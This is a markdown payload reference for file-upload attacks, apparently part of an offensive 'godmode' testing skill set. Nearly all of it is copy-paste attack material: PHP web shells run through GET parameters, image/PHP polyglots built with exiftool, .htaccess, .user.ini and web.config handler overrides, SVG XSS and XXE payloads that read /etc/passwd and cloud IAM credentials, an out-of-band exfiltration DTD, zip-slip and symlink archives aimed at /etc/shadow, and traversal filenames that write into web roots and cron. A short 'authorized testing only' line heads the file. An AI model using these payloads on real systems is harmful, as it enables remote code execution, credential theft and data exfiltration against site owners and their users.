# File Upload Payload Arsenal — `godmode-file-upload`

Exhaustive, copy-paste set. **Authorized testing only.** Pick by stack and by which validation layer blocked you. `SKILL.md` carries the curated subset and the methodology; this file is the long tail. Every payload notes when/why it works.

> **Acceptance ≠ execution.** Always re-request the stored file to confirm it runs. Keep PoCs benign (fingerprint shells), uniquely named, and delete them afterward — record path + SHA for cleanup.

---

## 1. Executable-extension matrix (by handler)

Try each where the matching runtime is present. The server runs a file by the extension *it* maps, which is not always the one the deny-list checked.

```text
# PHP (Apache mod_php / PHP-FPM)
.php .php2 .php3 .php4 .php5 .php6 .php7 .pht .phtml .phtm .phar .phps .pgif .inc .hphp .ctp .module
# ASP classic / ASP.NET (IIS)
.asp .aspx .asa .asax .ascx .ashx .asmx .cer .cdx .cshtml .vbhtml .config .soap .svc
# JSP (Tomcat / JBoss / WebLogic)
.jsp .jspx .jspf .jsw .jsv .jtml .war
# Perl / CGI
.pl .pm .cgi .lib
# Python (where upload dir is WSGI/served)
.py .pyc
# ColdFusion
.cfm .cfml .cfc .dbm
# Server-side includes
.shtml .stm .shtm
```

### Extension mangling (filesystem / parser quirks)

```text
shell.php.          trailing dot (Windows strips it; config matched "...php." not ".php")
shell.php%20        trailing space
shell.php%00.png    null byte (legacy PHP<5.3.4, some C-based parsers)
shell.php;.png      semicolon (older IIS executed up to the ";")
shell.php:.jpg      NTFS alternate data stream
shell.pHp  shell.PHP case variation (case-sensitive deny-list, case-insensitive FS)
shell.php.png  shell.png.php  shell.jpg.php    double extension
shell.p\nhp         newline inside the filename field
shell.php.........  many trailing dots (Windows)
shell%2ephp         encoded dot
....//shell.php     nested traversal that survives one-pass ../ stripping
```

### Multipart parser confusion

```text
# Duplicate filename= — which does the server trust vs the WAF?
Content-Disposition: form-data; name="file"; filename="shell.php"; filename="ok.png"
# Mismatched name / double Content-Type headers in one part
Content-Type: image/png
Content-Type: application/x-php
# Boundary tricks: trailing data after the closing boundary, LF-only vs CRLF line endings
```

---

## 2. Magic bytes / signatures (prepend, then append code)

```text
GIF87a / GIF89a;                 image/gif   (printable, tolerant — the universal prefix)
\xFF\xD8\xFF\xE0..\xFF\xD9        image/jpeg  (JFIF; put code in a COM/EXIF segment for a true polyglot)
\x89PNG\r\n\x1a\n                 image/png
BM                               image/bmp
%PDF-1.5                         application/pdf
PK\x03\x04                       zip / jar / docx / xlsx / apk / odt
RIFF....WEBP                     image/webp
II*\x00 / MM\x00*                 image/tiff
\x1f\x8b                         gzip
```

```php
GIF89a;
<?php if(isset($_GET['c'])) system($_GET['c']); ?>
```

```bash
# Build a real JPEG/PHP polyglot by hiding code in an EXIF comment, then rename
exiftool -Comment='<?php system($_GET["c"]); ?>' legit.jpg -o poly.jpg && cp poly.jpg shell.php
# PNG tEXt chunk variant
exiftool -Comment='<?php system($_GET["c"]);?>' legit.png -o shell.php.png
```

---

## 3. Server-config uploads (highest value vs. extension allow-lists)

```apache
# .htaccess — Apache; run an allowed ext as PHP
AddType application/x-httpd-php .gif .png .jpg
# or force the handler
AddHandler application/x-httpd-php .gif
# SetHandler for a whole dir
<FilesMatch "\.(gif|png)$">
  SetHandler application/x-httpd-php
</FilesMatch>
```

```ini
; .user.ini (PHP-FPM / CGI — works even when AllowOverride None disables .htaccess)
auto_prepend_file=shell.gif
; shell.gif holds:  GIF89a;\n<?php system($_GET['c']);?>
```

```xml
<!-- web.config (IIS) — map an uploaded ext to a script processor, or serve raw ASP -->
<?xml version="1.0" encoding="UTF-8"?>
<configuration><system.webServer>
  <handlers accessPolicy="Read, Script, Write">
    <add name="poc" path="*.gif" verb="*" modules="FastCgiModule"
         scriptProcessor="C:\php\php-cgi.exe" resourceType="Unspecified"/>
  </handlers>
</system.webServer></configuration>
```

---

## 4. Polyglots (valid-media + executable/scriptable in a second context)

```text
GIF/JS      GIF89a/*comment*/=alert(1);//    served as text/html or sniffed -> XSS
PDF/JS      %PDF with embedded /JS /OpenAction -> runs in some PDF viewers
PDF/PHP     %PDF header + <?php ... ?>  where the dir executes PHP
HTML/image  BMP/PNG header + <script> body -> stored XSS when served with sniffable type
ZIP/*       PK header + appended data -> phar/jar deserialization, or office-macro container
PHAR        valid image + phar metadata -> PHP deserialization sink (see godmode-deserialization)
```

---

## 5. SVG — XSS / XXE / SSRF / local file read

```xml
<!-- Stored XSS when served inline -->
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>
<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.domain)</script></svg>
<svg xmlns="http://www.w3.org/2000/svg"><image href="1" onerror="alert(document.domain)"/></svg>
<svg xmlns="http://www.w3.org/2000/svg"><a xlink:href="javascript:alert(1)"><text x="0" y="20">x</text></a></svg>
```

```xml
<!-- XXE / SSRF when the SVG is parsed server-side (rasteriser, thumbnailer, metadata) -->
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>

<!-- Cloud metadata SSRF -->
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY x SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">]>
<svg xmlns="http://www.w3.org/2000/svg"><text>&x;</text></svg>

<!-- OOB exfil via external DTD when direct reflection is blind -->
<!DOCTYPE svg [<!ENTITY % ext SYSTEM "http://<id>.oast.site/x.dtd"> %ext;]>
```

SVG is frequently allow-listed as "an image" but is XML + script. Confirm it is served **inline** (not `Content-Disposition: attachment`) before claiming XSS.

---

## 6. Archive extraction — zip-slip, symlink, tar, zip-bomb

```bash
# Zip Slip: entry name escapes the extraction dir
evilarc shell.php -o unix -d 10 -p var/www/html/        # builds ../../../../ prefixed entries
python3 -c "import zipfile;z=zipfile.ZipFile('slip.zip','w');z.writestr('../../../../var/www/html/shell.php','<?php system(\$_GET[0]);?>');z.close()"

# Symlink-in-archive: extract a link to a sensitive file, then read it back through the app
ln -s /etc/passwd link && zip --symlinks out.zip link
# tar preserves symlinks/paths too
ln -s /etc/shadow s && tar -cvf eviltar.tar s

# Absolute-path entry (some extractors honor it)
#   entry name: /var/www/html/shell.php

# Zip-bomb (DoS the extractor) — SIZE-CAP YOUR TESTS, do not stress production
#   nested/overlapping entries; keep test archives tiny to prove the missing cap only
```

Applies to any plugin/theme import, backup restore, "upload a folder", or document pipeline that extracts `zip`/`tar`/`jar`/`apk`. Snyk's Zip Slip research lists affected libraries per language.

---

## 7. Path traversal via filename

```text
filename="../../../../var/www/html/shell.php"
filename="..%2f..%2f..%2fshell.php"                 URL-encoded
filename="..%252f..%252fshell.php"                  double-encoded (proxy decodes twice)
filename="....//....//shell.php"                    survives naive ../ -> "" one-pass strip
filename="..\..\..\inetpub\wwwroot\shell.aspx"      Windows backslash
filename="/etc/cron.d/poc"                          absolute path (overwrite a config/cron)
```

---

## 8. Image-parser / document-processor RCE triggers

```text
# ImageTragick (CVE-2016-3714) — MVG/MSL delegate command injection
#   file "poc.mvg" or "poc.svg" with:  image over 0,0 0,0 'url(https://x/";id;")'
# Ghostscript -dSAFER bypass classes via EPS/PDF embedded PostScript (patch-dependent)
# CVE-2025-53101 (< 7.1.2-0 / 6.9.13-26): stack overflow when the attacker controls a `magick mogrify` output
#   filename template (consecutive %d); not triggered by image content alone — check whether any filename you
#   supply reaches such a template
# libvips / Pillow / exiv2 memory-safety bugs — match the exact library version to a current CVE
```

Fingerprint the processor first (force a descriptive error; inspect conversion artifacts / headers), then match a **verified** CVE for that exact version against NVD / the vendor advisory — never assume.

---

## 9. Reachability recovery (no execution without the URL)

```text
- Response body / Location / JSON field returning the stored path or id
- Predictable path: /uploads/<original-name>, /files/<md5(name)>, date-based dirs
- Directory listing enabled on the upload dir
- IDOR on a download endpoint: /download?id=N  (see godmode-idor)
- Signed-URL leak / referer / sitemap / backup files
```

---

## 10. Content-Type values worth cycling

```text
image/png  image/jpeg  image/gif  image/svg+xml  image/webp
application/octet-stream  application/pdf  text/plain  multipart/form-data
# Also: send the part with NO Content-Type, or with two conflicting ones.
```
